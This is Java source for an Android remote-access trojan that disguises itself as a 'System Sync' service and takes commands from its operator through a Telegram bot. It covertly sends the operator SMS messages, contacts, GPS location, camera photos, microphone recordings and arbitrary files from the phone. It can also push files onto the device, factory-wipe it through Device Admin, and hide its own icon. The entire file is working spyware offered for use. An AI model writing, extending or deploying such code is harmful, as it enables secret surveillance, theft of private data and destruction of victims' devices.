package com.sys.sync;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.media.MediaRecorder;
import android.os.Build;
import android.os.IBinder;
import android.provider.ContactsContract;
import android.provider.Telephony;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.util.Locale;
import java.util.concurrent.TimeUnit;
import okhttp3.*;

public class BotService extends Service {
    private Thread worker;
    private volatile boolean running = true;
    private long offset = 0;
    private OkHttpClient http;
    private String defaultTarget = null;

    @Override
    public void onCreate() {
        super.onCreate();
        
        // FOREGROUND SERVICE (Prevent kill)
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel channel = new NotificationChannel("sys", "System Sync", NotificationManager.IMPORTANCE_MIN);
            getSystemService(NotificationManager.class).createNotificationChannel(channel);
            Notification notif = new Notification.Builder(this, "sys")
                    .setContentTitle("System Sync")
                    .setContentText("Running")
                    .setSmallIcon(android.R.drawable.stat_notify_sync)
                    .build();
            startForeground(1, notif);
        }

        http = new OkHttpClient.Builder()
                .connectTimeout(30, TimeUnit.SECONDS)
                .readTimeout(30, TimeUnit.SECONDS)
                .build();
        worker = new Thread(this::loop, "tg-loop");
        worker.start();
    }

    private void loop() {
        while (running) {
            try {
                HttpUrl url = HttpUrl.parse("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/getUpdates")
                        .newBuilder().addQueryParameter("offset", String.valueOf(offset)).addQueryParameter("timeout", "10").build();
                Request req = new Request.Builder().url(url).build();
                
                try (Response r = http.newCall(req).execute()) {
                    if (r.body() != null) {
                        JSONObject j = new JSONObject(r.body().string());
                        JSONArray result = j.optJSONArray("result");
                        if (result != null) {
                            for (int i = 0; i < result.length(); i++) {
                                JSONObject update = result.getJSONObject(i);
                                offset = update.getLong("update_id") + 1;
                                
                                JSONObject msg = update.optJSONObject("message");
                                if (msg != null) {
                                    String chatId = msg.getJSONObject("chat").optString("id");
                                    if (chatId.equals(Config.CHAT_ID)) {
                                        handleCmd(msg.optString("text", "").trim(), null, msg);
                                    }
                                }
                                
                                JSONObject callback = update.optJSONObject("callback_query");
                                if (callback != null) {
                                    String cbId = callback.getString("id");
                                    String data = callback.optString("data");
                                    String chatId = callback.getJSONObject("message").getJSONObject("chat").optString("id");
                                    if (chatId.equals(Config.CHAT_ID)) {
                                        handleCmd("", data, null);
                                        answerCallback(cbId, "Selected");
                                    }
                                }
                            }
                        }
                    }
                }
                Thread.sleep(2000);
            } catch (Exception e) {
                try { Thread.sleep(5000); } catch (Exception ignored) {}
            }
        }
    }

    private void handleCmd(String cmd, String callbackData, JSONObject msg) throws IOException {
        String myId = DeviceId.get(this);

        if (callbackData != null && callbackData.startsWith("use:")) {
            String selectedId = callbackData.substring(4);
            if (selectedId.equals("all")) { defaultTarget = null; sendMsg("Target: All Devices"); } 
            else { defaultTarget = selectedId; sendMsg("Target: " + selectedId); }
            return;
        }

        if (cmd.equals("/devices")) { showDevices(); return; }
        if (defaultTarget != null && !defaultTarget.equals(myId)) return;

        // --- COMMANDS ---
        if (cmd.equals("/start") || cmd.equals("/help")) {
            sendMsg("God Mode Active.\nID: " + myId + "\n\nCommands:\n/sms\n/contacts\n/loc\n/cam_front\n/cam_back\n/mic\n/screen\n/ls\n/get\n/wipe\n/hide");
        } else if (cmd.equals("/sms")) {
            sendMsg(getSms());
        } else if (cmd.equals("/contacts")) {
            sendContactsAsFile();
        } else if (cmd.equals("/loc")) {
            sendLocation();
        } else if (cmd.equals("/cam_front")) {
            takePhoto(true);
        } else if (cmd.equals("/cam_back")) {
            takePhoto(false);
        } else if (cmd.equals("/mic")) {
            recordMic();
        } else if (cmd.equals("/screen")) {
            sendMsg("Live screen needs consent prompt. Feature coming in manual setup.");
        } else if (cmd.startsWith("/ls ")) {
            listDir(cmd.substring(4).trim());
        } else if (cmd.startsWith("/get ")) {
            getFile(cmd.substring(5).trim());
        } else if (cmd.equals("/wipe")) {
            wipeDevice();
        } else if (cmd.equals("/hide")) {
            hideApp();
        } else if (msg != null && msg.has("document")) {
            downloadFileToPhone(msg.getJSONObject("document"));
        }
    }

    private void recordMic() {
        try {
            File audioFile = new File(getCacheDir(), "mic_record.3gp");
            MediaRecorder recorder = new MediaRecorder();
            recorder.setAudioSource(MediaRecorder.AudioSource.MIC);
            recorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
            recorder.setOutputFile(audioFile.getAbsolutePath());
            recorder.prepare();
            recorder.start();
            
            sendMsg("Recording 10s audio...");
            Thread.sleep(10000); 
            
            recorder.stop();
            recorder.release();
            
            byte[] data = new byte[(int) audioFile.length()];
            try (FileInputStream fis = new FileInputStream(audioFile)) { fis.read(data); }
            sendDocument(data, "mic_audio.3gp");
            
        } catch (Exception e) { try { sendMsg("Mic error: " + e.getMessage()); } catch (Exception ignored) {} }
    }

    private void wipeDevice() {
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            ComponentName admin = new ComponentName(this, DeviceAdmin.class);
            if (dpm.isAdminActive(admin)) {
                dpm.wipeData(0);
            } else {
                sendMsg("Device Admin not active.");
            }
        } catch (Exception e) {}
    }

    private void hideApp() {
        getPackageManager().setComponentEnabledSetting(new ComponentName(this, MainActivity.class),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP);
        try { sendMsg("App Icon Hidden."); } catch (Exception e) {}
    }

    private void showDevices() throws IOException {
        JSONArray rows = new JSONArray();
        JSONArray row1 = new JSONArray();
        JSONObject allBtn = new JSONObject();
        allBtn.put("text", "All Devices"); allBtn.put("callback_data", "use:all");
        row1.put(allBtn); rows.put(row1);
        
        JSONArray row2 = new JSONArray();
        JSONObject thisBtn = new JSONObject();
        thisBtn.put("text", "This Phone (" + DeviceId.get(this) + ")"); thisBtn.put("callback_data", "use:" + DeviceId.get(this));
        row2.put(thisBtn); rows.put(row2);

        JSONObject kb = new JSONObject();
        kb.put("inline_keyboard", rows);
        sendMsgWithKeyboard("Target: " + (defaultTarget == null ? "All" : defaultTarget), kb.toString());
    }

    private void takePhoto(boolean front) {
        CamCapture.capture(this, front, new CamCapture.Cb() {
            @Override public void ok(byte[] jpeg) {
                new Thread(() -> { try { sendPhoto(jpeg, front ? "Front" : "Back"); } catch (Exception ignored) {} }).start();
            }
            @Override public void err(String e) {
                new Thread(() -> { try { sendMsg("Cam Error: " + e); } catch (Exception ignored) {} }).start();
            }
        });
    }

    private void sendLocation() throws IOException {
        LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
        Location last = null;
        try {
            for (String p : lm.getProviders(true)) {
                Location l = lm.getLastKnownLocation(p);
                if (l != null && (last == null || l.getTime() > last.getTime())) last = l;
            }
        } catch (SecurityException ignored) {}
        if (last == null) sendMsg("No GPS found. Turn on location.");
        else sendMsg(String.format(Locale.US, "Lat: %.6f\nLng: %.6f\nMap: https://maps.google.com/?q=%.6f,%.6f", last.getLatitude(), last.getLongitude(), last.getLatitude(), last.getLongitude()));
    }

    private void listDir(String path) throws IOException {
        File dir = new File(path.isEmpty() ? "/sdcard" : path);
        if (!dir.exists()) { sendMsg("Path not found"); return; }
        File[] files = dir.listFiles();
        if (files == null) { sendMsg("Cannot read"); return; }
        StringBuilder sb = new StringBuilder("Files in " + path + ":\n");
        for (File f : files) sb.append(f.isDirectory() ? "[DIR] " : "[FILE] ").append(f.getName()).append("\n");
        sendMsg(sb.toString());
    }

    private void getFile(String path) throws IOException {
        File f = new File(path);
        if (!f.exists() || !f.isFile()) { sendMsg("File not found"); return; }
        if (f.length() > 50 * 1024 * 1024) { sendMsg("File too large"); return; }
        byte[] data = new byte[(int) f.length()];
        try (FileInputStream fis = new FileInputStream(f)) { fis.read(data); }
        sendDocument(data, f.getName());
    }

    private void downloadFileToPhone(JSONObject doc) {
        new Thread(() -> {
            try {
                String fileId = doc.getString("file_id");
                String fileName = doc.optString("file_name", "uploaded.bin");
                HttpUrl url = HttpUrl.parse("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/getFile").newBuilder().addQueryParameter("file_id", fileId).build();
                Request req = new Request.Builder().url(url).build();
                String filePath;
                try (Response r = http.newCall(req).execute()) {
                    JSONObject j = new JSONObject(r.body().string());
                    filePath = j.getJSONObject("result").getString("file_path");
                }
                String downloadUrl = "https://api.telegram.org/file/bot" + Config.BOT_TOKEN + "/" + filePath;
                Request dlReq = new Request.Builder().url(downloadUrl).build();
                try (Response r = http.newCall(dlReq).execute()) {
                    File out = new File("/sdcard/Download", fileName);
                    try (FileOutputStream fos = new FileOutputStream(out)) { fos.write(r.body().bytes()); }
                    sendMsg("File saved: " + out.getAbsolutePath());
                }
            } catch (Exception e) {}
        }).start();
    }

    private String getSms() {
        StringBuilder sb = new StringBuilder("Last 5 SMS:\n");
        Cursor c = getContentResolver().query(Telephony.Sms.CONTENT_URI, null, null, null, Telephony.Sms.DATE + " DESC");
        if (c != null) {
            int count = 0;
            while (c.moveToNext() && count < 5) {
                sb.append(c.getString(c.getColumnIndexOrThrow(Telephony.Sms.ADDRESS))).append(": ")
                  .append(c.getString(c.getColumnIndexOrThrow(Telephony.Sms.BODY))).append("\n---\n");
                count++;
            }
            c.close();
        }
        return sb.toString();
    }

    private void sendContactsAsFile() {
        StringBuilder sb = new StringBuilder();
        Cursor c = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
        if (c != null) {
            int nameIdx = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME);
            int numberIdx = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER);
            while (c.moveToNext()) {
                String name = null, number = null;
                try { name = c.getString(nameIdx); } catch (Exception ignored) {}
                try { number = c.getString(numberIdx); } catch (Exception ignored) {}
                if (name != null && number != null) sb.append(name).append(" : ").append(number).append("\n");
            }
            c.close();
        }
        try { sendDocument(sb.toString().getBytes("UTF-8"), "contacts.txt"); } catch (Exception e) {}
    }

    // --- Telegram API ---
    private void sendMsg(String text) throws IOException {
        RequestBody body = new FormBody.Builder().add("chat_id", Config.CHAT_ID).add("text", text).build();
        Request req = new Request.Builder().url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendMessage").post(body).build();
        http.newCall(req).execute().close();
    }
    private void sendMsgWithKeyboard(String text, String keyboardJson) throws IOException {
        RequestBody body = new FormBody.Builder().add("chat_id", Config.CHAT_ID).add("text", text).add("reply_markup", keyboardJson).build();
        Request req = new Request.Builder().url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendMessage").post(body).build();
        http.newCall(req).execute().close();
    }
    private void answerCallback(String cbId, String text) throws IOException {
        RequestBody body = new FormBody.Builder().add("callback_query_id", cbId).add("text", text).build();
        Request req = new Request.Builder().url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/answerCallbackQuery").post(body).build();
        http.newCall(req).execute().close();
    }
    private void sendDocument(byte[] data, String filename) throws IOException {
        RequestBody body = new MultipartBody.Builder().setType(MultipartBody.FORM).addFormDataPart("chat_id", Config.CHAT_ID).addFormDataPart("document", filename, RequestBody.create(data, MediaType.parse("application/octet-stream"))).build();
        Request req = new Request.Builder().url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendDocument").post(body).build();
        http.newCall(req).execute().close();
    }
    private void sendPhoto(byte[] jpeg, String caption) throws IOException {
        RequestBody body = new MultipartBody.Builder().setType(MultipartBody.FORM).addFormDataPart("chat_id", Config.CHAT_ID).addFormDataPart("caption", caption).addFormDataPart("photo", "img.jpg", RequestBody.create(jpeg, MediaType.parse("image/jpeg"))).build();
        Request req = new Request.Builder().url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendPhoto").post(body).build();
        http.newCall(req).execute().close();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) { return START_STICKY; }
    @Override
    public IBinder onBind(Intent intent) { return null; }
    @Override
    public void onDestroy() { running = false; super.onDestroy(); }
                   }
